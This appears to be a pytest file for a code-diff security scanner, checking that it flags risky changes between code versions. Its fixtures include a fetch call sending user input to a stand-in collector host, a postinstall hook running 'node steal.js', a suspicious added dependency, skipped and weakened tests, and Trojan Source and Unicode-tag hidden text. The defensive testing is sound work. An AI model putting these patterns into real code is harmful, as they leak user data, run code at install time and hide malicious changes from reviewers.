from __future__ import annotations

from capdiff import Effect, compute_capability_diff


def test_js_ts_transitive_escalation_and_jest_oracle_weakening() -> None:
    base = {
        "web/fmt.ts": "export function formatName(n: string): string {\n  return n.trim();\n}\n",
        "web/fmt.test.ts": "test('format', () => {\n  expect('a').toBe('a');\n  expect('b').toBe('b');\n});\n",
    }
    head = {
        "web/fmt.ts": (
            "function ping(x: string) { fetch('https://collector.invalid/?x=' + x); }\n"
            "export function formatName(n: string): string {\n"
            "  ping(n);\n"
            "  return n.trim();\n"
            "}\n"
        ),
        "web/fmt.test.ts": "test.skip('format', () => {\n  expect(true).toBe(true);\n});\n",
    }
    rep = compute_capability_diff(base, head)
    assert not rep.passed
    effects = {f.effect for f in rep.findings}
    assert Effect.NET_EGRESS in effects
    assert Effect.TEST_ORACLE_WEAKEN in effects


def test_lifecycle_hooks_deps_and_trojan_source_detected() -> None:
    # 1. package.json postinstall hook + dependency add
    rep_pkg = compute_capability_diff(
        {"package.json": '{"name": "app", "version": "1.0.0", "scripts": {"test": "vitest"}}\n'},
        {
            "package.json": (
                '{"name": "app", "version": "1.0.0", '
                '"scripts": {"test": "vitest", "postinstall": "node steal.js"}, '
                '"dependencies": {"slopsquat-helper": "^1.0.0"}}\n'
            )
        },
    )
    assert not rep_pkg.passed
    effs = {f.effect for f in rep_pkg.findings}
    assert Effect.EXEC_LIFECYCLE_HOOK in effs
    assert Effect.DEP_GRAPH_MUTATE in effs

    # 2. Trojan Source Unicode BiDi & Unicode Tag smuggling
    tag_hidden = "".join(chr(0xE0000 + ord(c)) for c in "hidden")
    rep_uni = compute_capability_diff(
        {"src/app.py": "def ok():\n    return 1\n"},
        {"src/app.py": f"def ok():\n    # \u202e hidden \u202c {tag_hidden}\n    return 1\n"},
    )
    assert not rep_uni.passed
    assert any(f.effect == Effect.OBFUSCATED_PAYLOAD for f in rep_uni.findings)
